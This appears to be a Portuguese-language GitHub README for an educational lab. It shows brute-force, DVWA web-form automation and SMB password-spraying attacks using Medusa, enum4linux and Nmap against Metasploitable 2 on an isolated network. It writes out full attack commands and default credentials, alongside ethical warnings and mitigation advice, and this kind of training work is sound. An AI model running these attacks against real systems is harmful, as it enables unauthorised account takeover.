# Simulação de Ataques de Força Bruta com Kali Linux e Medusa

![Ambiente](https://img.shields.io/badge/Ambiente-VirtualBox%20Host--Only-blue)
![Atacante](https://img.shields.io/badge/SO-Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Ferramenta](https://img.shields.io/badge/Ferramenta-Medusa-red)
![Alvo](https://img.shields.io/badge/Alvo-Metasploitable%202%20%7C%20DVWA-orange)
![Propósito](https://img.shields.io/badge/Prop%C3%B3sito-Educacional%20%2F%20DIO-brightgreen)

Projeto prático desenvolvido como parte do desafio da **DIO (Digital Innovation One)** para demonstrar, em ambiente controlado e isolado, como ocorrem ataques de **força bruta**, **automação em formulário web** e **password spraying** utilizando **Kali Linux** e **Medusa** contra **Metasploitable 2** e **DVWA**, além de propor medidas concretas de defesa e mitigação.

> [!WARNING]
> **Aviso Ético e Legal:** Todo o conteúdo, scripts e wordlists deste repositório têm finalidade **estritamente educacional** e devem ser executados **exclusivamente em laboratório local isolado** (rede *Host-Only* no VirtualBox) com máquinas intencionalmente vulneráveis (Metasploitable 2 e DVWA). Executar testes de força bruta ou enumeração contra sistemas sem autorização expressa é crime (no Brasil, tipificado pela Lei nº 12.737/2012 e Art. 154-A do Código Penal).

---

## Sumário

1. [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
2. [Arquitetura do Laboratório](#arquitetura-do-laboratório)
3. [Estrutura do Repositório](#estrutura-do-repositório)
4. [Configuração do Ambiente](#configuração-do-ambiente)
5. [Fase 1: Reconhecimento com Nmap](#fase-1-reconhecimento-com-nmap)
6. [Cenário 1: Força Bruta em FTP](#cenário-1-força-bruta-em-ftp)
7. [Cenário 2: Automação de Tentativas em Formulário Web (DVWA)](#cenário-2-automação-de-tentativas-em-formulário-web-dvwa)
8. [Cenário 3: Enumeração SMB e Password Spraying](#cenário-3-enumeração-smb-e-password-spraying)
9. [Comparativo dos Cenários Testados](#comparativo-dos-cenários-testados)
10. [Recomendações de Mitigação](#recomendações-de-mitigação)
11. [Uso dos Scripts Automatizados](#uso-dos-scripts-automatizados)
12. [Evidências Visuais](#evidências-visuais)
13. [Lições Aprendidas e Reflexões](#lições-aprendidas-e-reflexões)
14. [Referências Oficiais](#referências-oficiais)

---

## Objetivos de Aprendizagem

- Compreender a mecânica e o impacto de ataques de força bruta e *password spraying* em serviços reais (FTP, HTTP/Web e SMB).
- Utilizar o **Kali Linux**, **Nmap**, **enum4linux**, **smbclient** e **Medusa** para auditoria de segurança em ambiente controlado.
- Reconhecer fraquezas de autenticação (senhas padrão, ausência de *rate limiting*, falta de bloqueio de conta e enumeração anônima).
- Propor medidas práticas de hardening e defesa em profundidade (*Blue Team*).
- Documentar o processo técnico de forma reproduzível e clara no GitHub.

---

## Arquitetura do Laboratório

As duas máquinas virtuais operam isoladas da internet e da rede doméstica por meio de uma interface **Host-Only** no VirtualBox (`192.168.56.0/24`).

```mermaid
flowchart LR
    K["Kali Linux (Atacante)<br/>192.168.56.101<br/>Nmap | Medusa | enum4linux | smbclient"]
    N(("Rede Host-Only<br/>vboxnet0<br/>192.168.56.0/24"))
    M["Metasploitable 2 (Alvo)<br/>192.168.56.102<br/>FTP:21 | HTTP/DVWA:80 | SMB:139/445"]

    K <-->|"Tráfego isolado de laboratório"| N
    N <-->|"Serviços intencionalmente vulneráveis"| M
```

> Os endereços IP acima (`192.168.56.101` e `192.168.56.102`) são **exemplos**. Ajuste-os de acordo com os IPs exibidos pelo seu VirtualBox (`ip a` no Kali e `ifconfig` no Metasploitable 2).

---

## Estrutura do Repositório

```text
dio-brute-force-medusa/
├── README.md                        # Documentação completa do projeto
├── .gitignore                       # Ignora logs, cookies e saídas temporárias
├── wordlists/
│   ├── users.txt                    # Lista simples de usuários (FTP / SMB)
│   ├── passwords.txt                # Lista simples de senhas fracas/padrão
│   ├── dvwa_users.txt               # Usuários comuns do DVWA
│   └── dvwa_passwords.txt           # Senhas fracas para teste no DVWA
├── scripts/
│   ├── 01_recon_nmap.sh             # Script de reconhecimento de portas e serviços
│   ├── 02_ftp_bruteforce.sh         # Script de força bruta FTP com Medusa
│   ├── 03_dvwa_webform.sh           # Script de automação web-form no DVWA
│   └── 04_smb_enum_and_spray.sh     # Script de enumeração SMB + password spraying
├── docs/
│   ├── mitigacoes.md                # Guia aprofundado de prevenção e hardening
│   └── checklist-entrega.md         # Passo a passo para executar, capturar prints e entregar
└── images/
    └── README.md                    # Convenção de nomes para suas capturas de tela
```

---

## Configuração do Ambiente

### 1. Pré-requisitos

- **Oracle VirtualBox** instalado no host.
- VM **Kali Linux** (imagem oficial `.ova` ou `.vbox`).
- VM **Metasploitable 2** (inclui FTP, Samba/SMB e o **DVWA** pré-instalado).

### 2. Configurando a Rede Interna (*Host-Only*)

1. No VirtualBox, acesse **Ferramentas → Rede → Host-only Networks** e verifique (ou crie) o adaptador `VirtualBox Host-Only Ethernet Adapter` com DHCP habilitado na faixa `192.168.56.0/24`.
2. Nas configurações de **Rede** da VM **Kali Linux**:
   - **Adaptador 1:** Conectado a **Placa de rede exclusiva de hospedeiro (Host-only Adapter)**.
   - *(Opcional)* Se precisar baixar pacotes ou clonar este repositório no Kali, mantenha temporariamente um Adaptador 2 em NAT e desabilite-o antes de iniciar os testes.
3. Nas configurações de **Rede** da VM **Metasploitable 2**:
   - **Adaptador 1:** Conectado a **Placa de rede exclusiva de hospedeiro (Host-only Adapter)**.
   - **Atenção:** Nunca exponha o Metasploitable 2 em modo *Bridge* (ponte).

### 3. Validando IPs e Conectividade

No **Metasploitable 2** (credenciais padrão: `msfadmin` / `msfadmin`):
```bash
ifconfig
```

No **Kali Linux**:
```bash
ip a
ping -c 4 192.168.56.102
```

Verifique se o **Medusa** está instalado no Kali:
```bash
medusa -V
```

---

## Fase 1: Reconhecimento com Nmap

Antes de qualquer teste de autenticação, realizamos a identificação das portas e versões dos serviços expostos no alvo:

```bash
nmap -sV -sC -p 21,80,139,445 192.168.56.102
```

**Serviços esperados no Metasploitable 2:**

| Porta | Protocolo | Serviço | Aplicação / Observação |
| :---: | :---: | :---: | --- |
| `21` | TCP | FTP | `vsftpd 2.3.4` (permite múltiplas tentativas sem bloqueio) |
| `80` | TCP | HTTP | Apache com aplicação **DVWA** em `/dvwa/` |
| `139` / `445` | TCP | SMB | Samba (`smbd`) — permite enumeração e autenticação NTLM |

---

## Cenário 1: Força Bruta em FTP

### Objetivo
Testar combinações de usuários (`wordlists/users.txt`) e senhas (`wordlists/passwords.txt`) contra o servidor FTP do Metasploitable 2.

### Comando Medusa

```bash
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -P wordlists/passwords.txt \
       -M ftp \
       -t 4 \
       -f
```

**Explicação das flags:**
- `-h`: IP do alvo.
- `-U`: arquivo contendo a wordlist de usuários.
- `-P`: arquivo contendo a wordlist de senhas.
- `-M ftp`: módulo FTP do Medusa.
- `-t 4`: quantidade de threads simultâneas (conexões paralelas).
- `-f`: interrompe o ataque assim que a primeira credencial válida for encontrada.

### Dica para Listar Todas as Credenciais Válidas
Para fins de auditoria completa no laboratório, remova a flag `-f`:
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

### Validação do Acesso

Após o Medusa retornar `ACCOUNT FOUND` (por exemplo, `msfadmin:msfadmin`, `user:user` ou `postgres:postgres`), valide manualmente:

```bash
ftp 192.168.56.102
```
Dentro da sessão FTP, execute `ls`, `pwd` e `quit` para confirmar o acesso e registrar a evidência.

---

## Cenário 2: Automação de Tentativas em Formulário Web (DVWA)

No Metasploitable 2, o DVWA geralmente está acessível em:
```text
http://192.168.56.102/dvwa/
```

### Opção A: Formulário de Login Principal (`/dvwa/login.php`)

No DVWA clássico incluído no Metasploitable 2 (versão 1.0.7), a tela de login envia uma requisição `POST` com os campos `username`, `password` e `Login=Login`, e exibe `"Login failed"` quando a senha está incorreta.

```bash
medusa -h 192.168.56.102 \
       -U wordlists/dvwa_users.txt \
       -P wordlists/dvwa_passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Login failed" \
       -t 2 \
       -f
```

### Opção B: Módulo *Brute Force* do DVWA (`/dvwa/vulnerabilities/brute/`)

1. Acesse `http://192.168.56.102/dvwa/` no navegador e faça login (`admin` / `password`).
2. Em **DVWA Security**, altere o nível para **Low** e clique em *Submit*.
3. Copie o valor do seu cookie `PHPSESSID` usando o DevTools do navegador (**F12 → Application/Storage → Cookies**).
4. Execute o Medusa passando o cookie via `CUSTOM-HEADER`:

```bash
medusa -h 192.168.56.102 \
       -u admin \
       -P wordlists/dvwa_passwords.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"incorrect" \
       -m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=SEU_PHPSESSID_AQUI" \
       -t 2 \
       -f
```

> [!NOTE]
> **Por que `DENY-SIGNAL` é essencial?** O módulo `web-form` considera uma tentativa bem-sucedida quando o texto de erro configurado em `DENY-SIGNAL` **não aparece** na resposta HTTP. Em versões mais recentes do DVWA (ou níveis *High*/*Impossible*), existe um campo anti-CSRF (`user_token`) renovado a cada requisição, o que bloqueia ataques simples de força bruta sem automação adicional de extração de token.

### Validação do Acesso

Teste a credencial descoberta (`admin` / `password`) diretamente no navegador ou via `curl` no ambiente de laboratório para confirmar a mensagem *"Welcome to the password protected area admin"*.

---

## Cenário 3: Enumeração SMB e Password Spraying

Diferentemente da força bruta tradicional (muitas senhas para um único usuário), o **password spraying** testa **uma única senha comum** contra **vários usuários válidos** de uma só vez. Essa técnica reduz significativamente a chance de acionar políticas de bloqueio de conta (*account lockout*).

### Etapa 1: Enumeração de Usuários

Use o `enum4linux` para consultar informações expostas pelo Samba (sessão nula / *null session*):

```bash
enum4linux -U 192.168.56.102
```

Você também pode extrair apenas os nomes de usuário e salvar em um arquivo para usar no ataque:

```bash
enum4linux -U 192.168.56.102 | grep "user:\[" | awk -F'[][]' '{print $2}' | sort -u > wordlists/smb_enum_users.txt
cat wordlists/smb_enum_users.txt
```

### Etapa 2: Password Spraying com Medusa (`smbnt`)

Com a lista de usuários enumerados (ou usando `wordlists/users.txt`), execute o spray com uma senha comum por vez (ex.: `msfadmin`) e poucas threads (`-t 2`):

```bash
medusa -h 192.168.56.102 \
       -U wordlists/users.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 2
```

*(Opcional)* Para simular uma segunda rodada com outra senha comum após aguardar a janela de reset de bloqueio em ambientes reais:
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p "password" -M smbnt -t 2
```

### Etapa 3: Validação do Acesso com `smbclient`

Liste os compartilhamentos disponíveis usando a credencial identificada:

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

Conecte-se a um compartilhamento acessível (ex.: `tmp`) para validar a leitura:

```bash
smbclient //192.168.56.102/tmp -U msfadmin
```

---

## Comparativo dos Cenários Testados

| Cenário | Porta / Protocolo | Técnica | Módulo Medusa | Principais Vulnerabilidades Exploradas | Mitigação Prioritária |
| --- | :---: | --- | :---: | --- | --- |
| **1. FTP** | `21/TCP` | Força bruta tradicional | `ftp` | Senhas padrão, tráfego em texto claro, sem limite de tentativas | Substituir por **SFTP/SSH com chaves**, Fail2Ban e senhas fortes |
| **2. DVWA Web** | `80/TCP` | Automação de formulário | `web-form` | Credenciais fracas, uso de `GET`, ausência de *rate limit*/CSRF/MFA | **Rate limiting**, HTTPS, bcrypt/Argon2, MFA e tokens CSRF |
| **3. SMB** | `139, 445/TCP` | Enumeração + *Password Spraying* | `smbnt` | Enumeração anônima (*null session*), reutilização de senhas | Desabilitar `SMBv1`/null sessions, bloqueio de conta e monitoramento SIEM |

---

## Recomendações de Mitigação

As medidas defensivas completas estão detalhadas em [`docs/mitigacoes.md`](docs/mitigacoes.md). Em resumo:

1. **Política de senhas e MFA:** senhas longas/únicas (ou *passphrases*), eliminação de credenciais padrão e autenticação multifator sempre que possível.
2. **Controle de tentativas (*Rate Limiting* e *Account Lockout*):** limitar requisições por IP e por conta, aplicando atraso progressivo (*exponential backoff*) ou ferramentas como **Fail2Ban**.
3. **Hardening de protocolos:** migrar FTP para **SFTP** com autenticação por chave pública; restringir SMB à rede interna, usar SMBv3 e desabilitar sessões nulas.
4. **Segurança em aplicações web:** usar sempre `POST` sobre HTTPS, proteção **CSRF**, cookies com flags `HttpOnly`, `Secure` e `SameSite`, e *CAPTCHA* adaptativo após falhas repetidas.
5. **Detecção e resposta:** centralizar logs (SIEM), monitorar picos de falhas `4625` (Windows/SMB) ou erros `401`/`Login failed` e configurar alertas de múltiplas contas falhando a partir do mesmo IP (assinatura típica de *password spraying*).

---

## Uso dos Scripts Automatizados

Os scripts em [`scripts/`](scripts/) padronizam os comandos do laboratório e exigem confirmação do IP alvo via argumento (evitando execuções acidentais).

```bash
chmod +x scripts/*.sh

# 1. Reconhecimento com Nmap
./scripts/01_recon_nmap.sh 192.168.56.102

# 2. Força bruta FTP
./scripts/02_ftp_bruteforce.sh 192.168.56.102

# 3. Automação DVWA (login principal ou módulo brute com PHPSESSID)
./scripts/03_dvwa_webform.sh 192.168.56.102 login
./scripts/03_dvwa_webform.sh 192.168.56.102 brute SEU_PHPSESSID_AQUI

# 4. Enumeração SMB e password spraying
./scripts/04_smb_enum_and_spray.sh 192.168.56.102 msfadmin
```

---

## Evidências Visuais

Salve suas capturas de tela na pasta [`images/`](images/) seguindo os nomes descritos em [`images/README.md`](images/README.md) para que elas apareçam automaticamente abaixo:

### 1. Rede Host-Only no VirtualBox e Reconhecimento Nmap
![Rede Host-Only no VirtualBox](images/01-virtualbox-hostonly.png)
![Resultado da varredura Nmap](images/02-nmap-recon.png)

### 2. Força Bruta em FTP e Validação
![Execução do Medusa no serviço FTP](images/03-ftp-medusa.png)
![Validação de acesso via cliente FTP](images/04-ftp-validacao.png)

### 3. Automação em Formulário Web (DVWA)
![Configuração do DVWA em nível Low](images/05-dvwa-config.png)
![Execução do Medusa no formulário web do DVWA](images/06-dvwa-medusa.png)

### 4. Enumeração SMB e Password Spraying
![Enumeração de usuários com enum4linux](images/07-smb-enum4linux.png)
![Execução do password spraying com Medusa no SMB](images/08-smb-medusa-spray.png)

---

## Lições Aprendidas e Reflexões

> *Personalize esta seção com as suas próprias observações após rodar as VMs!*

- **Velocidade vs. Ruído:** Executar múltiplas threads no Medusa acelera o ataque, mas gera um volume evidente de logs de falha e pode derrubar serviços antigos ou disparar bloqueios rapidamente.
- **Força Bruta vs. Password Spraying:** A enumeração de usuários antes do ataque transforma tentativas aleatórias em um teste direcionado muito mais eficiente — reforçando por que impedir *null sessions* e respostas de erro distintas ("usuário não existe" vs. "senha inválida") é essencial.
- **Segurança em Camadas:** Mesmo que uma senha fraca exista, controles complementares (isolamento de rede, SFTP com chave, Fail2Ban, MFA e monitoramento ativo) reduzem drasticamente a superfície de exploração.

---

## Referências Oficiais

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação e Repositório Oficial](https://github.com/jmk-foofus/medusa)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)
- [OWASP — Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [GitHub Docs — Guia de Sintaxe Markdown](https://docs.github.com/pt/get-started/writing-on-github)
